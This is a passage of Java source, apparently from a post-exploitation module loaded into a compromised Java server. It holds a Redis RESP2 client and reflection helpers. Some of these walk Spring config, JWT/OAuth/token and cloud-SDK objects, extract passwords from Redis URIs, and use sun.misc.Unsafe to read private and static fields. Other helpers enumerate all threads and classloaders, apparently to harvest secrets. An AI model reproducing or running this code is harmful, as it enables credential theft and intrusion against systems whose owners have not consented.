            throw new IOException("unexpected EOF reading RESP2 prefix");
        }
        String line = readResp2Line(is);
        if (prefix == '+') {
            return new Object[]{"simple_string", line};
        }
        if (prefix == '-') {
            return new Object[]{"error", line};
        }
        if (prefix == ':') {
            try {
                return new Object[]{"integer", Long.valueOf(Long.parseLong(line.trim()))};
            } catch (NumberFormatException nfe) {
                throw new IOException("invalid RESP2 integer: " + line);
            }
        }
        if (prefix == '$') {
            int len = parseResp2Length(line, "bulk");
            if (len < 0) {
                return new Object[]{"nil", null};
            }
            if (len > MAX_RESP_BULK) {
                throw new IOException("RESP2 bulk string exceeds max size: " + len);
            }
            byte[] data = new byte[len];
            int off = 0;
            while (off < len) {
                int n = is.read(data, off, len - off);
                if (n < 0) throw new IOException("unexpected EOF reading RESP2 bulk");
                off += n;
            }
            // consume \r\n
            int cr = is.read();
            int lf = is.read();
            if (cr != '\r' || lf != '\n') {
                throw new IOException("malformed RESP2 bulk terminator");
            }
            return new Object[]{"bulk_string", utf8String(data)};
        }
        if (prefix == '*') {
            int count = parseResp2Length(line, "array");
            if (count < 0) {
                return new Object[]{"nil", null};
            }
            if (count > MAX_RESP_ARRAY) {
                throw new IOException("RESP2 array count exceeds max size: " + count);
            }
            List list = new ArrayList(count);
            for (int i = 0; i < count; i++) {
                Object[] elem = readResp2Value(is, depth + 1);
                list.add(elem[1]);
            }
            return new Object[]{"array", list};
        }
        throw new IOException("unexpected RESP2 type byte: " + (char) prefix);
    }

    private static int parseResp2Length(String line, String kind) throws IOException {
        String trimmed = line == null ? "" : line.trim();
        if ("-1".equals(trimmed)) {
            return -1;
        }
        int val;
        try {
            val = Integer.parseInt(trimmed);
        } catch (NumberFormatException nfe) {
            throw new IOException("invalid RESP2 " + kind + " length: " + line);
        }
        if (val < 0) {
            throw new IOException("invalid negative RESP2 " + kind + " length: " + line);
        }
        return val;
    }

    private static boolean containsWhitespace(String s) {
        if (s == null) return false;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c <= ' ' || Character.isWhitespace(c)) {
                return true;
            }
        }
        return false;
    }

    private static String readResp2Line(InputStream is) throws IOException {
        ByteArrayOutputStream buf = new ByteArrayOutputStream(64);
        int prev = -1;
        while (true) {
            int b = is.read();
            if (b < 0) throw new IOException("unexpected EOF reading RESP2 line");
            if (prev == '\r' && b == '\n') {
                byte[] arr = buf.toByteArray();
                int len = arr.length > 0 ? arr.length - 1 : 0;
                return new String(arr, 0, len, "UTF-8");
            }
            buf.write(b);
            prev = b;
            if (buf.size() > 65536) {
                throw new IOException("RESP2 line exceeds 64KiB");
            }
        }
    }

    private static List parseRedisCommandArgs(Object raw) {
        List out = new ArrayList();
        if (raw == null) return out;
        if (raw instanceof List) {
            List list = (List) raw;
            for (int i = 0; i < list.size(); i++) {
                Object item = list.get(i);
                out.add(item instanceof byte[] ? (byte[]) item : stringVal(item));
            }
            return out;
        }
        if (raw instanceof Object[]) {
            Object[] arr = (Object[]) raw;
            for (int i = 0; i < arr.length; i++) {
                Object item = arr[i];
                out.add(item instanceof byte[] ? (byte[]) item : stringVal(item));
            }
            return out;
        }
        String s = stringVal(raw).trim();
        if (s.length() > 0) {
            return splitShellTokens(s);
        }
        return out;
    }

    private static List splitShellTokens(String s) {
        List tokens = new ArrayList();
        StringBuffer cur = new StringBuffer();
        boolean inQuote = false;
        char quoteChar = 0;
        boolean hasToken = false;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (inQuote) {
                if (c == '\\' && i + 1 < s.length()) {
                    cur.append(s.charAt(++i));
                } else if (c == quoteChar) {
                    inQuote = false;
                } else {
                    cur.append(c);
                }
                continue;
            }
            if (c == '\'' || c == '"') {
                inQuote = true;
                quoteChar = c;
                hasToken = true;
            } else if (c <= ' ' || Character.isWhitespace(c)) {
                if (hasToken) {
                    tokens.add(cur.toString());
                    cur.setLength(0);
                    hasToken = false;
                }
            } else {
                cur.append(c);
                hasToken = true;
            }
        }
        if (hasToken) {
            tokens.add(cur.toString());
        }
        return tokens;
    }

    private static Object normalizeJavaReplyToNtlv(Object val) {
        if (val == null) return null;
        if (val instanceof Boolean || val instanceof Integer || val instanceof Long || val instanceof String) {
            return val;
        }
        if (val instanceof Number) {
            return new Long(((Number) val).longValue());
        }
        if (val instanceof byte[]) {
            return utf8String((byte[]) val);
        }
        if (val instanceof List) {
            List src = (List) val;
            List out = new ArrayList(src.size());
            for (int i = 0; i < src.size(); i++) {
                out.add(normalizeJavaReplyToNtlv(src.get(i)));
            }
            return out;
        }
        if (val instanceof Object[]) {
            Object[] arr = (Object[]) val;
            List out = new ArrayList(arr.length);
            for (int i = 0; i < arr.length; i++) {
                out.add(normalizeJavaReplyToNtlv(arr[i]));
            }
            return out;
        }
        if (val instanceof Map) {
            Map src = (Map) val;
            Map out = new LinkedHashMap();
            for (Iterator it = src.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                out.put(stringVal(e.getKey()), normalizeJavaReplyToNtlv(e.getValue()));
            }
            return out;
        }
        return String.valueOf(val);
    }

    private static String inferReplyType(Object norm) {
        if (norm == null) return "nil";
        if (norm instanceof Number) return "integer";
        if (norm instanceof Boolean) return "boolean";
        if (norm instanceof List) return "array";
        if (norm instanceof Map) return "map";
        return "string";
    }

    private static String formatReplyText(Object norm) {
        if (norm == null) return "(nil)";
        if (norm instanceof List) {
            List l = (List) norm;
            StringBuffer sb = new StringBuffer();
            for (int i = 0; i < l.size(); i++) {
                if (i > 0) sb.append('\n');
                sb.append(formatReplyText(l.get(i)));
            }
            return sb.toString();
        }
        if (norm instanceof Map) {
            Map m = (Map) norm;
            StringBuffer sb = new StringBuffer();
            int idx = 0;
            for (Iterator it = m.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                if (idx++ > 0) sb.append('\n');
                sb.append(e.getKey()).append(": ").append(formatReplyText(e.getValue()));
            }
            return sb.toString();
        }
        return String.valueOf(norm);
    }

    // ==================== Shared Reflection & Encoding Utilities ====================

    private static boolean shouldTraverseConfigObject(String lower) {
        return lower.indexOf("nacos") >= 0 || lower.indexOf("apollo") >= 0 || lower.indexOf("consul") >= 0
                || lower.indexOf("config") >= 0 || lower.indexOf("properties") >= 0;
    }

    private static boolean shouldTraverseAuthObject(String lower) {
        return lower.indexOf("jwt") >= 0 || lower.indexOf("oauth") >= 0 || lower.indexOf("security") >= 0
                || lower.indexOf("token") >= 0 || lower.indexOf("auth") >= 0 || lower.indexOf("nimbus") >= 0
                || lower.indexOf("signer") >= 0 || lower.indexOf("verifier") >= 0;
    }

    private static boolean shouldTraverseCloudObject(String lower) {
        return isCloudSdkClass(lower) || lower.indexOf("oss") >= 0 || lower.indexOf("cos") >= 0
                || lower.indexOf("obs") >= 0 || lower.indexOf("s3") >= 0 || lower.indexOf("sts") >= 0;
    }

    private static void enqueueChildFields(Object obj, String pathLabel, int nextDepth, List queue) {
        Class cls = obj.getClass();
        for (int c = 0; cls != null && cls != Object.class && c < 6; c++) {
            Field[] fs = cls.getDeclaredFields();
            for (int i = 0; i < fs.length; i++) {
                Field f = fs[i];
                if (Modifier.isStatic(f.getModifiers()) || f.getType().isPrimitive()) continue;
                try {
                    f.setAccessible(true);
                    Object v = f.get(obj);
                    if (v != null && !(v instanceof String) && !(v instanceof Number) && !(v instanceof Boolean) && !(v instanceof Class)) {
                        queue.add(new Object[]{pathLabel + "." + f.getName(), v, new Integer(nextDepth)});
                    }
                } catch (Throwable ignored) {}
            }
            cls = cls.getSuperclass();
        }
    }

    private static Map readPropertySourceMap(Object ps) {
        Map out = new LinkedHashMap();
        if (ps == null) return out;
        try {
            Object namesObj = invokeNoArg(ps, "getPropertyNames");
            if (namesObj instanceof String[]) {
                String[] names = (String[]) namesObj;
                for (int i = 0; i < names.length; i++) {
                    Object v = invokeMethod(ps, "getProperty", new Class[]{String.class}, new Object[]{names[i]});
                    out.put(names[i], unwrapOriginTracked(v));
                }
                return out;
            }
        } catch (Throwable ignored) {}
        try {
            Object src = invokeNoArg(ps, "getSource");
            if (src instanceof Map) {
                for (Iterator it = ((Map) src).entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    out.put(String.valueOf(e.getKey()), unwrapOriginTracked(e.getValue()));
                }
            }
        } catch (Throwable ignored) {}
        return out;
    }

    private static String unwrapOriginTracked(Object raw) {
        if (raw == null) return "";
        if (raw.getClass().getName().indexOf("OriginTrackedValue") >= 0) {
            Object v = invokeNoArgSafe(raw, "getValue");
            return safePlaintext(v != null ? v : raw);
        }
        return safePlaintext(raw);
    }

    private static String safePlaintext(Object v) {
        if (v == null) return "";
        String s;
        if (v instanceof byte[]) {
            s = utf8String((byte[]) v);
        } else if (v instanceof char[]) {
            s = new String((char[]) v);
        } else {
            s = String.valueOf(v);
        }
        if (s.length() > MAX_STRING_VAL) {
            return s.substring(0, MAX_STRING_VAL);
        }
        return s;
    }

    private static byte[][] toByteMatrix(List args) {
        byte[][] out = new byte[args.size()][];
        for (int i = 0; i < args.size(); i++) {
            Object a = args.get(i);
            out[i] = (a instanceof byte[]) ? (byte[]) a : utf8Bytes(stringVal(a));
        }
        return out;
    }

    private static void parseRedisUriIntoMap(String addr, Map info) {
        if (addr == null || addr.length() == 0) return;
        String s = addr.trim();
        if (s.startsWith("rediss://")) {
            info.put("ssl", "true");
            s = s.substring(9);
        } else if (s.startsWith("redis://")) {
            s = s.substring(8);
        }
        int at = s.lastIndexOf('@');
        if (at >= 0) {
            String auth = s.substring(0, at);
            s = s.substring(at + 1);
            int c = auth.indexOf(':');
            if (c >= 0) {
                putIfNonEmpty(info, "username", auth.substring(0, c));
                putIfNonEmpty(info, "password", auth.substring(c + 1));
            } else {
                putIfNonEmpty(info, "password", auth);
            }
        }
        int slash = s.indexOf('/');
        if (slash >= 0) {
            putIfNonEmpty(info, "database", s.substring(slash + 1));
            s = s.substring(0, slash);
        }
        int colon = s.lastIndexOf(':');
        if (colon > 0) {
            putIfNonEmpty(info, "host", s.substring(0, colon));
            putIfNonEmpty(info, "port", s.substring(colon + 1));
        } else if (s.length() > 0) {
            putIfNonEmpty(info, "host", s);
        }
    }

    private static String extractHostPortHost(Object hp) {
        if (hp == null) return "";
        return firstString(invokeNoArgSafe(hp, "getHost"), getFieldVal(hp, "host"));
    }

    private static String extractHostPortPort(Object hp) {
        if (hp == null) return "";
        return firstString(invokeNoArgSafe(hp, "getPort"), getFieldVal(hp, "port"));
    }

    private static String describeAppContext(Object ac) {
        String id = firstString(invokeNoArgSafe(ac, "getId"), invokeNoArgSafe(ac, "getApplicationName"), invokeNoArgSafe(ac, "getDisplayName"));
        return id.length() > 0 ? id : ac.getClass().getSimpleName();
    }

    private static boolean isApplicationContextLike(Object obj) {
        if (obj == null) return false;
        String name = obj.getClass().getName();
        return name.indexOf("ApplicationContext") >= 0
                || implementsInterfaceNamed(obj.getClass(), "org.springframework.context.ApplicationContext");
    }

    private static boolean implementsInterfaceNamed(Class cls, String targetName) {
        Class cur = cls;
        while (cur != null && cur != Object.class) {
            if (targetName.equals(cur.getName())) return true;
            Class[] ifaces = cur.getInterfaces();
            for (int i = 0; i < ifaces.length; i++) {
                if (implementsInterfaceNamed(ifaces[i], targetName)) return true;
            }
            cur = cur.getSuperclass();
        }
        return false;
    }

    private static Class findInterfaceOrClass(Object obj, String simpleSuffix) {
        Class cur = obj.getClass();
        while (cur != null && cur != Object.class) {
            Class[] ifaces = cur.getInterfaces();
            for (int i = 0; i < ifaces.length; i++) {
                if (ifaces[i].getName().endsWith(simpleSuffix)) return ifaces[i];
            }
            cur = cur.getSuperclass();
        }
        return obj.getClass();
    }

    private static Class findLoadedClass(ClassLoader cl, String name) {
        if (cl == null || name == null) return null;
        try {
            Method m = ClassLoader.class.getDeclaredMethod("findLoadedClass", new Class[]{String.class});
            m.setAccessible(true);
            Object res = m.invoke(cl, new Object[]{name});
            if (res instanceof Class) return (Class) res;
        } catch (Throwable ignored) {}
        try {
            return Class.forName(name, false, cl);
        } catch (Throwable ignored) {}
        return null;
    }

    private static void addLoaderChain(ClassLoader cl, IdentityHashMap all) {
        ClassLoader cur = cl;
        for (int i = 0; cur != null && i < 32; i++) {
            if (all.containsKey(cur)) break;
            all.put(cur, Boolean.TRUE);
            try { cur = cur.getParent(); } catch (Throwable ignored) { break; }
        }
    }

    private static List collectAllThreads() {
        Map byId = new LinkedHashMap();
        try {
            ThreadGroup g = Thread.currentThread().getThreadGroup();
            while (g != null && g.getParent() != null) g = g.getParent();
            if (g != null) {
                int cap = Math.max(64, g.activeCount() * 2 + 32);
                Thread[] buf = new Thread[cap];
                int n = g.enumerate(buf, true);
                for (int i = 0; i < n; i++) {
                    if (buf[i] != null) byId.put(new Long(buf[i].getId()), buf[i]);
                }
            }
        } catch (Throwable ignored) {}
        try {
            Map traces = Thread.getAllStackTraces();
            for (Iterator it = traces.keySet().iterator(); it.hasNext();) {
                Thread t = (Thread) it.next();
                if (t != null) byId.put(new Long(t.getId()), t);
            }
        } catch (Throwable ignored) {}
        return new ArrayList(byId.values());
    }

    private static volatile Object cachedUnsafe;
    private static volatile boolean cachedUnsafeDone;

    private static Object getSunUnsafe() {
        if (cachedUnsafeDone) return cachedUnsafe;
        try {
            Class uc = Class.forName("sun.misc.Unsafe", false, null);
            Field uf = uc.getDeclaredField("theUnsafe");
            uf.setAccessible(true);
            cachedUnsafe = uf.get(null);
        } catch (Throwable ignored) {
            cachedUnsafe = null;
        }
        cachedUnsafeDone = true;
        return cachedUnsafe;
    }

    private static Object readStaticField(Class cls, String name) {
        if (cls == null) return null;
        Field f = null;
        try {
            f = cls.getDeclaredField(name);
            f.setAccessible(true);
            return f.get(null);
        } catch (Throwable ignored) {}
        if (f != null) {
            try {
                Object u = getSunUnsafe();
                if (u != null) {
                    Class uc = u.getClass();
                    Object base = uc.getMethod("staticFieldBase", new Class[]{Field.class}).invoke(u, new Object[]{f});
                    Object off = uc.getMethod("staticFieldOffset", new Class[]{Field.class}).invoke(u, new Object[]{f});
                    return uc.getMethod("getObject", new Class[]{Object.class, Long.TYPE}).invoke(u, new Object[]{base, off});
                }
            } catch (Throwable ignored) {}
        }
        return null;
    }

    private static Object getFieldVal(Object obj, String fieldName) {
        if (obj == null || fieldName == null) return null;
        Class cls = obj.getClass();
        for (int depth = 0; cls != null && cls != Object.class && depth < 8; depth++) {
            Field f = null;
            try {
                f = cls.getDeclaredField(fieldName);
                f.setAccessible(true);
                return f.get(obj);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
                continue;
            } catch (Throwable ignored) {}
            if (f != null && !f.getType().isPrimitive()) {
                try {
                    Object u = getSunUnsafe();
                    if (u != null) {
                        Class uc = u.getClass();
                        Object off = uc.getMethod("objectFieldOffset", new Class[]{Field.class}).invoke(u, new Object[]{f});
                        return uc.getMethod("getObject", new Class[]{Object.class, Long.TYPE}).invoke(u, new Object[]{obj, off});
                    }
                } catch (Throwable ignored) {}
            }
            return null;
        }
        return null;
    }

    private static Object invokeNoArg(Object obj, String methodName) throws Exception {
        Method m = obj.getClass().getMethod(methodName, new Class[0]);
        try { m.setAccessible(true); } catch (Throwable ignored) {}
        return m.invoke(obj, new Object[0]);
    }

    private static Object invokeNoArgSafe(Object obj, String methodName) {
        if (obj == null) return null;
        try {
            return invokeNoArg(obj, methodName);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeMethod(Object obj, String methodName, Class[] paramTypes, Object[] params) throws Exception {
        Method m = obj.getClass().getMethod(methodName, paramTypes);
        try { m.setAccessible(true); } catch (Throwable ignored) {}
        return m.invoke(obj, params);
    }

    private static Object invokeMethodSafe(Object obj, String methodName, Class[] paramTypes, Object[] params) {
        if (obj == null) return null;
        try {
            return invokeMethod(obj, methodName, paramTypes, params);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Method findMethod(Class cls, String name, Class[] paramTypes) {
        try {
            Method m = cls.getMethod(name, paramTypes);
            try { m.setAccessible(true); } catch (Throwable ignored) {}
            return m;
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String firstString(Object a, Object b) {
        if (a != null && stringVal(a).length() > 0) return stringVal(a);
        if (b != null && stringVal(b).length() > 0) return stringVal(b);
        return "";
    }

    private static String firstString(Object a, Object b, Object c) {
        String s = firstString(a, b);
        if (s.length() > 0) return s;
        return c != null ? stringVal(c) : "";
    }

    private static String firstString(Object a, Object b, Object c, Object d) {
        String s = firstString(a, b, c);
        if (s.length() > 0) return s;
        return d != null ? stringVal(d) : "";
    }

    private static String firstString(Object a, Object b, Object c, Object d, Object e) {
        String s = firstString(a, b, c, d);
        if (s.length() > 0) return s;
        return e != null ? stringVal(e) : "";
    }

    private static String firstStringArr(Object[] arr) {
        if (arr == null) return "";
        for (int idx = 0; idx < arr.length; idx++) {
            if (arr[idx] != null) {
                String s = stringVal(arr[idx]);
                if (s.length() > 0) return s;
            }
        }
        return "";
    }

    private static Object firstNonNull(Object a, Object b) {
        return a != null ? a : b;
    }

    private static Object firstNonNull(Object a, Object b, Object c) {
        if (a != null) return a;
        return b != null ? b : c;
    }

    private static Object firstNonNull(Object a, Object b, Object c, Object d) {
        if (a != null) return a;
        if (b != null) return b;
        return c != null ? c : d;
    }

    private static void putIfNonEmpty(Map m, String key, String val) {
        if (val != null && val.length() > 0) m.put(key, val);
    }

    private static String tryPrintableUtf8(byte[] b) {
        if (b == null || b.length == 0) return null;
        for (int i = 0; i < b.length; i++) {
            int c = b[i] & 0xff;
            if (c < 0x20 && c != '\t' && c != '\r' && c != '\n') return null;
            if (c == 0x7f) return null;
        }
        return utf8String(b);
    }

    private static String base64Encode(byte[] data) {
        StringBuffer sb = new StringBuffer(((data.length + 2) / 3) * 4);
        int i = 0;
        while (i < data.length) {
            int b0 = data[i++] & 0xff;
            int b1 = (i < data.length) ? (data[i++] & 0xff) : -1;
            int b2 = (i < data.length) ? (data[i++] & 0xff) : -1;
            sb.append(B64_CHARS[b0 >>> 2]);
            sb.append(B64_CHARS[((b0 & 0x03) << 4) | (b1 >= 0 ? (b1 >>> 4) : 0)]);
            sb.append(b1 >= 0 ? B64_CHARS[((b1 & 0x0f) << 2) | (b2 >= 0 ? (b2 >>> 6) : 0)] : '=');
            sb.append(b2 >= 0 ? B64_CHARS[b2 & 0x3f] : '=');
        }
        return sb.toString();
    }

    private static String hexEncode(byte[] b) {
        StringBuffer sb = new StringBuffer(b.length * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xff;
            sb.append(HEX.charAt(v >>> 4));
            sb.append(HEX.charAt(v & 0x0f));
        }
        return sb.toString();
    }

    private static byte[] utf8Bytes(String s) {
        if (s == null) return new byte[0];
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static String utf8String(byte[] b) {
        if (b == null) return "";
        try { return new String(b, "UTF-8"); } catch (Throwable t) { return new String(b); }
    }

    private static String argString(Map args, String key, String def) {
        if (args == null) return def;
        Object v = args.get(key);
        if (v == null) return def;
        return stringVal(v);
    }

    private static String stringVal(Object v) {
        if (v == null) return "";
        if (v instanceof byte[]) return utf8String((byte[]) v);
        if (v instanceof char[]) return new String((char[]) v);
        return String.valueOf(v);
    }

    private static int parseInt(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Throwable t) { return def; }
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg == null ? code : msg);
    }
}
